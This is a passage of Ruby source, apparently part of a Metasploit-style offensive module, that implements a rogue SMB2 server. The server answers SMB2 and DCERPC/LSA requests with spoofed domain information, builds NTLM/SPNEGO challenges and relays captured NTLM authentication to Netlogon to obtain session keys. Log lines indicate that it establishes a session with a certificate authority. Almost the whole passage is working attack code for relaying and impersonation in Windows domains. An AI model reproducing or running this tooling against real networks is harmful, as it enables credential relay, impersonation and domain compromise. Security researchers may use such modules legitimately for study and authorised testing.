      send_smb2_packet(conn, hdr + body)
      print_good('Rogue SMB: Session established with CA')
      return [sess_key, sign_key, true]
    end

    send_smb2_error(conn, msg_id, 0xC0000016, session_id)
    [nil, nil, false]
  end

  def extract_ntlmssp(buf)
    return buf if buf.nil? || buf.empty?
    return buf if buf.start_with?("NTLMSSP\x00".b)

    idx = buf.index("NTLMSSP\x00".b)
    return nil if idx.nil?

    buf[idx..]
  end

  def relay_ntlm_auth(ntlm_auth)
    lm_len = ntlm_auth[12, 2].unpack1('v')
    lm_off = ntlm_auth[16, 4].unpack1('V')
    lm_resp = begin
      ntlm_auth[lm_off, lm_len]
    rescue StandardError
      ''.b
    end

    nt_len = ntlm_auth[20, 2].unpack1('v')
    nt_off = ntlm_auth[24, 4].unpack1('V')
    nt_resp = begin
      ntlm_auth[nt_off, nt_len]
    rescue StandardError
      ''.b
    end

    dom_len = ntlm_auth[28, 2].unpack1('v')
    dom_off = ntlm_auth[32, 4].unpack1('V')
    domain = begin
      ntlm_auth[dom_off, dom_len]
    rescue StandardError
      ''.b
    end

    usr_len = ntlm_auth[36, 2].unpack1('v')
    usr_off = ntlm_auth[40, 4].unpack1('V')
    user = begin
      ntlm_auth[usr_off, usr_len]
    rescue StandardError
      ''.b
    end

    vprint_good("Rogue SMB: NTLM relay for #{nl_to_utf8(domain)}\\#{nl_to_utf8(user)}")

    unless @ntlm_validate
      vprint_warning('Rogue SMB: accepting auth without validation')
      return ["\x00".b * 16, nil]
    end

    challenge = Thread.current[:cg_smb_challenge] || @smb_challenge || ("\x00".b * 8)
    relay_key = netlogon_relay(domain, user, lm_resp, nt_resp, challenge)
    return [nil, nil] if relay_key.nil?

    enc_len = ntlm_auth[52, 2].unpack1('v').to_i
    enc_off = ntlm_auth[56, 4].unpack1('V').to_i
    enc_key = begin
      ntlm_auth[enc_off, enc_len]
    rescue StandardError
      nil
    end

    sess_key = if enc_key && enc_key.bytesize == 16
                 nl_rc4_encrypt(relay_key, enc_key)
               else
                 relay_key
               end

    vprint_good('Rogue SMB: session key negotiated')
    [sess_key, sess_key]
  end

  def handle_smb2_tree_connect(conn, pkt, msg_id)
    tree_id = 0x0001
    session_id = pkt[40, 8].unpack1('Q<')

    body = ''.b
    body << [16].pack('v')
    body << [0x02].pack('C')
    body << "\x00".b
    body << [0].pack('V')
    body << [0].pack('V')
    body << [0x001f01ff].pack('V')

    hdr = build_smb2_header(command: 0x0003, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: tree_id, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
    vprint_good('Rogue SMB: TreeConnectResponse sent')
  end

  def handle_smb2_create(conn, pkt, msg_id)
    session_id = pkt[40, 8].unpack1('Q<')
    req = pkt[SMB2_HDR_SIZE..].to_s
    name_off = begin
      req[44, 2].unpack1('v')
    rescue StandardError
      0
    end.to_i
    name_len = begin
      req[46, 2].unpack1('v')
    rescue StandardError
      0
    end.to_i
    fname = begin
      pkt[name_off, name_len].to_s.dup.force_encoding('UTF-16LE').encode('UTF-8')
    rescue StandardError
      ''
    end
    vprint_status("Rogue SMB: CREATE #{fname.inspect}")
    Thread.current[:cg_pipe_name] = fname.downcase

    persistent_id = Rex::Text.rand_text(8).b
    volatile_id = Rex::Text.rand_text(8).b
    now_int = Time.now.to_i * 10_000_000 + 116_444_736_000_000_000
    now_q = [now_int].pack('Q<')

    body = ''.b
    body << [89].pack('v')
    body << [0].pack('C')
    body << [0].pack('C')
    body << [0].pack('V')
    body << now_q * 4
    body << [0x10000].pack('Q<')
    body << [0x10000].pack('Q<')
    body << [0x80].pack('V')
    body << [0].pack('V')
    body << persistent_id + volatile_id
    body << [0].pack('V')
    body << [0].pack('V')

    hdr = build_smb2_header(command: 0x0005, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 1, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
    vprint_good('Rogue SMB: CreateResponse sent')
  end

  def handle_smb2_read(conn, pkt, msg_id)
    read_data = Thread.current[:cg_pending_rpc] || ''.b
    Thread.current[:cg_pending_rpc] = nil
    session_id = pkt[40, 8].unpack1('Q<')

    body = ''.b
    body << [17].pack('v')
    body << [SMB2_HDR_SIZE + 16].pack('C')
    body << "\x00".b
    body << [read_data.length].pack('V')
    body << [0].pack('V')
    body << [0].pack('V')
    body << read_data

    hdr = build_smb2_header(command: 0x0008, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 1, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
    vprint_good("Rogue SMB: ReadResponse sent (#{read_data.length} bytes)")
  end

  def handle_smb2_write(conn, pkt, msg_id, _session_key, _signing_key)
    req_body = pkt[SMB2_HDR_SIZE..]
    data_offset_field = begin
      req_body[2, 2].unpack1('v')
    rescue StandardError
      0
    end
    data_length = begin
      req_body[4, 4].unpack1('V')
    rescue StandardError
      0
    end
    write_data = begin
      pkt[data_offset_field, data_length]
    rescue StandardError
      ''.b
    end
    session_id = pkt[40, 8].unpack1('Q<')

    vprint_status("Rogue SMB: WRITE #{write_data.to_s.bytesize}B")

    dcerpc_response = process_dcerpc_data(write_data)
    if dcerpc_response && !dcerpc_response.empty?
      Thread.current[:cg_pending_rpc] = dcerpc_response
    end

    body = ''.b
    body << [17].pack('v')
    body << [0].pack('v')
    body << [data_length].pack('V')
    body << [0].pack('V')
    body << [0].pack('v')
    body << [0].pack('v')

    hdr = build_smb2_header(command: 0x0009, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 1, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def handle_smb2_close(conn, pkt, msg_id)
    session_id = pkt[40, 8].unpack1('Q<')
    body = ''.b
    body << [60].pack('v')
    body << [0].pack('v')
    body << "\x00".b * 56

    hdr = build_smb2_header(command: 0x0006, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 1, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def handle_smb2_ioctl(conn, pkt, msg_id)
    req_body = pkt[SMB2_HDR_SIZE..]
    ctl_code = begin
      req_body[4, 4].unpack1('V')
    rescue StandardError
      0
    end
    file_id = begin
      req_body[8, 16]
    rescue StandardError
      ("\x00".b * 16)
    end
    session_id = pkt[40, 8].unpack1('Q<')

    if ctl_code == 0x00140204 # FSCTL_VALIDATE_NEGOTIATE_INFO
      validate_resp = ''.b
      validate_resp << [0].pack('V')
      validate_resp << (@smb2_server_guid || SecureRandom.random_bytes(16))
      validate_resp << [1].pack('v')
      validate_resp << [0x0202].pack('v')

      body = ''.b
      body << [49].pack('v')
      body << [0].pack('v')
      body << [ctl_code].pack('V')
      body << file_id
      body << [0].pack('V')
      body << [0].pack('V')
      output_offset_pos = body.length
      body << [0].pack('V')
      body << [validate_resp.length].pack('V')
      body << [0].pack('V')
      body << [0].pack('V')
      output_offset = SMB2_HDR_SIZE + body.length
      body[output_offset_pos, 4] = [output_offset].pack('V')
      body << validate_resp

      hdr = build_smb2_header(command: 0x000B, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: pkt[36, 4].unpack1('V'), session_id: session_id)
      return send_smb2_packet(conn, hdr + body)
    end

    if ctl_code == 0x0011C017 # FSCTL_PIPE_TRANSCEIVE
      input_offset = begin
        req_body[24, 4].unpack1('V')
      rescue StandardError
        0
      end
      input_count = begin
        req_body[28, 4].unpack1('V')
      rescue StandardError
        0
      end
      input_data = begin
        pkt[input_offset, input_count]
      rescue StandardError
        ''.b
      end

      vprint_status("Rogue SMB: PIPE_TRANSCEIVE #{input_data.to_s.bytesize}B")

      dcerpc_resp = process_dcerpc_data(input_data)

      body = ''.b
      body << [49].pack('v')
      body << [0].pack('v')
      body << [ctl_code].pack('V')
      body << file_id
      body << [0].pack('V')
      body << [0].pack('V')
      output_offset_pos = body.length
      body << [0].pack('V')
      body << [(dcerpc_resp || '').length].pack('V')
      body << [0].pack('V')
      body << [0].pack('V')
      output_offset = SMB2_HDR_SIZE + body.length
      body[output_offset_pos, 4] = [output_offset].pack('V')
      body << (dcerpc_resp || ''.b)

    else
      body = ''.b
      body << [49].pack('v')
      body << [0].pack('v')
      body << [ctl_code].pack('V')
      body << file_id
      body << [0, 0, 0, 0, 0, 0].pack('VVVVVV')

    end
    hdr = build_smb2_header(command: 0x000B, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 1, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def handle_smb2_logoff(conn, pkt, msg_id)
    session_id = pkt[40, 8].unpack1('Q<')
    body = [4, 0].pack('vv')
    hdr = build_smb2_header(command: 0x0002, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 0, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def handle_smb2_tree_disconnect(conn, pkt, msg_id)
    session_id = pkt[40, 8].unpack1('Q<')
    body = [4, 0].pack('vv')
    hdr = build_smb2_header(command: 0x0004, status: 0, credits: 1, flags: 0, msg_id: msg_id, tree_id: 0, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def build_smb2_header(opts = {})
    hdr = ''.b
    hdr << SMB2_MAGIC
    hdr << [64].pack('v')
    hdr << [0].pack('v')
    hdr << [opts[:status]].pack('V')
    hdr << [opts[:command]].pack('v')
    hdr << [opts[:credits]].pack('v')
    hdr << [opts[:flags] | 0x00000001].pack('V')
    hdr << [0].pack('V')
    hdr << [opts[:msg_id]].pack('Q<')
    hdr << [0].pack('V')
    hdr << [opts[:tree_id]].pack('V')
    hdr << [opts[:session_id]].pack('Q<')
    hdr << "\x00".b * 16
    hdr
  end

  def send_smb2_packet(conn, data)
    data = smb2_sign(data, Thread.current[:cg_signing_key])
    conn.write([data.length].pack('N') + data)
  end

  def send_smb2_error(conn, msg_id, status, session_id = 0, command = 0, tree_id = 0)
    body = ''.b
    body << [9].pack('v')
    body << [0].pack('C')
    body << [0].pack('C')
    body << [0].pack('V')
    body << "\x00".b

    hdr = build_smb2_header(command: command, status: status, credits: 1, flags: 0x0001, msg_id: msg_id, tree_id: tree_id, session_id: session_id)
    send_smb2_packet(conn, hdr + body)
  end

  def smb2_sign(data, key)
    return data if key.nil? || data.bytesize < SMB2_HDR_SIZE

    pkt = data.dup.b
    flags = pkt[16, 4].unpack1('V') | 0x00000008
    pkt[16, 4] = [flags].pack('V')
    pkt[48, 16] = "\x00".b * 16
    sig = OpenSSL::HMAC.digest(OpenSSL::Digest.new('SHA256'), key, pkt)[0, 16]
    pkt[48, 16] = sig
    pkt
  end

  # ===========================================================================
  # DCERPC / LSA handlers
  # ===========================================================================

  def process_dcerpc_data(data)
    return ''.b if data.nil? || data.length < 8
    return ''.b unless data[0].ord == 5

    pkt_type = data[2].ord
    case pkt_type
    when 11 # BIND
      process_dcerpc_bind(data)
    when 14 # ALTER_CONTEXT
      process_dcerpc_alter_context(data)
    when 0  # REQUEST
      process_dcerpc_request(data)
    else
      ''.b
    end
  end

  def process_dcerpc_bind(data)
    build_dcerpc_bind_ack(data, 12)
  end

  def process_dcerpc_alter_context(data)
    build_dcerpc_bind_ack(data, 15)
  end

  def build_dcerpc_bind_ack(data, ptype)
    data_repr = data[4, 4].unpack1('V')
    call_id = data[12, 4].unpack1('V')
    num_ctx = data[24].ord
    ndr_uuid = nl_uuid_bin(NDR_TRANSFER_SYNTAX_UUID)

    results = ''.b
    idx = 28
    num_ctx.times do
      break if idx + 4 > data.bytesize

      n_xfer = data[idx + 2].ord
      idx += 4 + 20
      chosen = nil
      n_xfer.times do |i|
        syn = data[idx + (20 * i), 20]
        chosen = syn if syn && syn.bytesize == 20 && syn[0, 16] == ndr_uuid
      end
      idx += 20 * n_xfer

      if chosen
        results << [0, 0].pack('vv') << chosen
      else
        results << [2, 2].pack('vv') << ("\x00".b * 20)
      end
    end

    sec_addr = "\\PIPE\\#{Thread.current[:cg_pipe_name] || 'lsarpc'}\x00".b

    body = ''.b
    body << [0x10b8, 0x10b8].pack('vv')
    body << [0x12345678].pack('V')
    body << [sec_addr.bytesize].pack('v') << sec_addr
    body << ("\x00".b * ((4 - ((16 + body.bytesize) % 4)) % 4))
    body << [num_ctx, 0, 0].pack('CCv')
    body << results

    hdr = ''.b
    hdr << [5, 0, ptype, 0x03].pack('CCCC')
    hdr << [data_repr].pack('V')
    hdr << [16 + body.bytesize, 0].pack('vv')
    hdr << [call_id].pack('V')
    hdr + body
  end

  def process_dcerpc_request(data)
    return ''.b if data.bytesize < 24

    call_id = data[12, 4].unpack1('V')
    cont_id = data[20, 2].unpack1('v')
    opnum = data[22, 2].unpack1('v')
    stub = data[24..] || ''.b
    vprint_status("Rogue SMB: LSA request opnum #{opnum}")
    build_lsa_response(opnum, call_id, cont_id, stub)
  end

  def build_dcerpc_response(call_id, stub, cont_id = 0)
    body = ''.b
    body << [stub.bytesize].pack('V')
    body << [cont_id].pack('v')
    body << [0, 0].pack('CC')
    body << stub

    hdr = ''.b
    hdr << [5, 0, 2, 0x03].pack('CCCC')
    hdr << [0x10, 0, 0, 0].pack('CCCC')
    hdr << [16 + body.bytesize, 0].pack('vv')
    hdr << [call_id].pack('V')
    hdr + body
  end

  def build_lsa_response(opnum, call_id, cont_id, _stub)
    case opnum
    when 6, 44  # LsarOpenPolicy / LsarOpenPolicy2
      build_dcerpc_response(call_id, build_lsa_open_policy_stub, cont_id)
    when 7, 46  # LsarQueryInformationPolicy / ...Policy2
      build_dcerpc_response(call_id, build_lsa_query_policy_stub, cont_id)
    when 0      # LsarClose
      build_dcerpc_response(call_id, ("\x00".b * 20) + [0].pack('V'), cont_id)
    else
      build_dcerpc_fault(call_id, 0x1C010002)
    end
  end

  def build_dcerpc_fault(call_id, status)
    body = ''.b
    body << [0].pack('V')
    body << [0].pack('V')
    body << [status].pack('V')
    body << [0].pack('V')

    hdr = ''.b
    hdr << [5, 0, 3, 0x03].pack('CCCC')
    hdr << [0x10, 0, 0, 0].pack('CCCC')
    hdr << [16 + body.bytesize, 0].pack('vv')
    hdr << [call_id].pack('V')
    hdr + body
  end

  def build_lsa_open_policy_stub
    handle = [0].pack('V') + SecureRandom.random_bytes(16)
    Thread.current[:cg_lsa_handle] = handle
    vprint_good('Rogue SMB: LSA policy handle issued')
    handle + [0].pack('V')
  end

  def build_lsa_query_policy_stub
    lsa = RubySMB::Dcerpc::Lsarpc
    resp = LsaQueryPolicyDnsResponse.new
    resp.info_ptr_refid = 1
    resp.policy_information_class = lsa::POLICY_DNS_DOMAIN_INFORMATION

    info = resp.info
    info.name = rogue_domain_short
    info.dns_domain_name = datastore['DOMAIN']
    info.dns_forest_name = datastore['DOMAIN']

    if @rogue_domain_guid && @rogue_domain_guid.to_s.bytesize == 16
      begin
        info.domain_guid.read(@rogue_domain_guid)
      rescue StandardError
        nil
      end
    end

    begin
      nl_ptr(info.sid).assign(@rogue_domain_sid) if @rogue_domain_sid
    rescue StandardError
      nil
    end

    resp.error_status = 0
    stub = resp.to_binary_s
    vprint_good("Rogue SMB: LSA PolicyDnsDomainInformation for #{rogue_domain_short}/#{datastore['DOMAIN']}")
    stub
  end

  # ===========================================================================
  # SPNEGO / NTLM helpers
  # ===========================================================================

  def build_spnego_negotiate_init
    oid_ntlmssp = "\x2b\x06\x01\x04\x01\x82\x37\x02\x02\x0a".b
    oid_encoded = "\x06".b + ber_encode_length(oid_ntlmssp.length) + oid_ntlmssp
    seq_of = "\x30".b + ber_encode_length(oid_encoded.length) + oid_encoded
    mech_types = "\xa0".b + ber_encode_length(seq_of.length) + seq_of
    inner_seq = "\x30".b + ber_encode_length(mech_types.length) + mech_types
    neg_token_init = "\xa0".b + ber_encode_length(inner_seq.length) + inner_seq
    oid_spnego = "\x06\x06\x2b\x06\x01\x05\x05\x02".b
    gssapi_content = oid_spnego + neg_token_init
    "\x60".b + ber_encode_length(gssapi_content.length) + gssapi_content
  end

  def build_spnego_challenge(challenge)
    ntlm = build_ntlm_challenge_for_spnego(challenge)
    neg_state = "\xa0\x03\x0a\x01\x01".b
    oid_ntlmssp = "\x2b\x06\x01\x04\x01\x82\x37\x02\x02\x0a".b
    oid_encoded = "\x06".b + ber_encode_length(oid_ntlmssp.length) + oid_ntlmssp
    supported_mech = "\xa1".b + ber_encode_length(oid_encoded.length) + oid_encoded
    resp_token_data = "\x04".b + ber_encode_length(ntlm.length) + ntlm
    resp_token = "\xa2".b + ber_encode_length(resp_token_data.length) + resp_token_data
    seq_content = neg_state + supported_mech + resp_token
    sequence = "\x30".b + ber_encode_length(seq_content.length) + seq_content
    "\xa1".b + ber_encode_length(sequence.length) + sequence
  end

  def build_spnego_accept_completed
    neg_state = "\xa0\x03\x0a\x01\x00".b
    sequence = "\x30".b + ber_encode_length(neg_state.length) + neg_state
    "\xa1".b + ber_encode_length(sequence.length) + sequence
  end

  def build_ntlm_challenge_for_spnego(server_challenge)
    domain_nb = datastore['DOMAIN']&.split('.')&.first&.upcase || 'DOMAIN'
    domain_dns = datastore['DOMAIN'] || 'domain.local'
    hostname = @rogue_computer_name&.chomp('$') || 'ROGUE'

    domain_nb_utf16 = domain_nb.encode('UTF-16LE').b
    domain_dns_utf16 = domain_dns.encode('UTF-16LE').b
    hostname_utf16 = hostname.encode('UTF-16LE').b

    target_name = domain_dns_utf16
    target_name_offset = 56
    target_name_len = target_name.bytesize
    target_info_offset = target_name_offset + target_name_len

    av = proc { |id, val| [id, val.bytesize].pack('vv') + val }

    av_pairs = ''.b
    av_pairs << av.call(0x0002, domain_nb_utf16)
    av_pairs << av.call(0x0004, domain_dns_utf16)
    av_pairs << av.call(0x0001, hostname_utf16)
    av_pairs << av.call(0x0003, hostname_utf16)
    epoched = Time.now.to_i * 10_000_000 + 116_444_736_000_000_000
    av_pairs << av.call(0x0007, [epoched].pack('Q<'))
    av_pairs << av.call(0x0000, ''.b)

    target_info_len = av_pairs.bytesize
    flags = 0xE28A0217

    ntlm = "NTLMSSP\x00".b
    ntlm << [2].pack('V')
    ntlm << [target_name_len, target_name_len, target_name_offset].pack('vvV')
    ntlm << [flags].pack('V')
    ntlm << server_challenge
    ntlm << "\x00".b * 8
    ntlm << [target_info_len, target_info_len, target_info_offset].pack('vvV')
    ntlm << "\x0a\x00\x00\x00\x00\x00\x00\x0f".b
    ntlm << target_name
    ntlm << av_pairs
    ntlm
  end

  def generate_ntlm_challenge
    c = ::OpenSSL::Random.random_bytes(8)
    Thread.current[:cg_smb_challenge] = c
    @smb_challenge = c
    c
  end

  def ntlm_field(data, offset_field, length_field)
    len = data[length_field, 2].unpack1('v')
    off = data[offset_field, 4].unpack1('V')
    begin
      data[off, len]
    rescue StandardError
      ''.b
    end
  end

  # ===========================================================================
  # BER encoding / decoding helpers
  # ===========================================================================

  def ber_decode_length(data, offset = 0)
    return [0, offset] if offset >= data.length

    first = data[offset].ord
    offset += 1

    if first < 0x80
      return [first, offset]
    end

    num_bytes = first & 0x7F
    return [0, offset] if num_bytes == 0 || offset + num_bytes > data.length

    len = 0
    num_bytes.times do
      len = (len << 8) | data[offset].ord
      offset += 1
    end

    [len, offset]
  end

  def ber_encode_length(length)
    if length < 0x80
      [length].pack('C')
    elsif length < 0x100
      [0x81, length].pack('CC')
    elsif length < 0x10000
      [0x82, length >> 8, length & 0xFF].pack('CCC')
    else
      [0x83, length >> 16, (length >> 8) & 0xFF, length & 0xFF].pack('CCCC')
    end
  end

  def ber_parse_message(data)
    return [0, 0, ''.b] if data.length < 2
    return [0, 0, ''.b] if data[0].ord != 0x30

    msg_len, offset = ber_decode_length(data, 1)
    content = data[offset, msg_len] || ''.b
    return [0, 0, ''.b] if content.length < 6 || content[0].ord != 0x02

    mid_len = content[1].ord
    return [0, 0, ''.b] if mid_len > 4 || content.length < 2 + mid_len + 1

    mid = 0
    mid_len.times { |i| mid = (mid << 8) | content[2 + i].ord }
    op_offset = 2 + mid_len

    op_tag = content[op_offset].ord
    op_len, op_data_offset = ber_decode_length(content, op_offset + 1)
    op_payload = content[op_data_offset, op_len] || ''.b

    [mid, op_tag, op_payload]
  end

  def ber_read_string(data, offset)
    return ['', offset] if offset >= data.length

    offset += 1
    str_len, offset = ber_decode_length(data, offset)
    str = data[offset, str_len] || ''.b
    [str, offset + str_len]
  end

  def ber_read_integer(data, offset)
    return [0, offset] if offset >= data.length

    offset += 1
    int_len, offset = ber_decode_length(data, offset)
    val = 0
    int_len.times do
      val = (val << 8) | data[offset].ord
      offset += 1
    end
    [val, offset]
  end

  def ber_read_boolean(data, offset)
    return [false, offset] if offset >= data.length

    offset += 1
    len, offset = ber_decode_length(data, offset)
    val = len.positive? ? data[offset].ord != 0 : false
    [val, offset + len]
  end

  def ber_encode_integer(value)
    v = value.to_i
    bytes = []
    if v.zero?
      bytes = [0]
    else
      while v > 0
        bytes.unshift(v & 0xFF)
        v >>= 8
      end
      bytes.unshift(0) if bytes.first >= 0x80
    end
    ''.b << [0x02].pack('C') << ber_encode_length(bytes.length) << bytes.pack('C*')
  end

  def ber_build_message(msg_id, op_tag, op_payload)
    op = ''.b << [op_tag].pack('C') << ber_encode_length(op_payload.length) << op_payload
    content = ber_encode_integer(msg_id) + op
    ''.b << 0x30.chr << ber_encode_length(content.length) << content
  end

  def ber_encode_result(code)
    ''.b << [0x0A].pack('C') << ber_encode_length(1) << [code].pack('C')
  end

  def ber_encode_string(str)
    s = str.to_s.b
    ''.b << [0x04].pack('C') << ber_encode_length(s.bytesize) << s
  end

  def ber_encode_set(items)
    content = items.join
    ''.b << [0x31].pack('C') << ber_encode_length(content.length) << content
  end

  def ber_encode_sequence(items)
    content = items.join
    ''.b << [0x30].pack('C') << ber_encode_length(content.length) << content
  end

  def ber_encode_search_result_done(code)
    ''.b << ber_encode_result(code) << ber_encode_string('') << ber_encode_string('')
  end

end
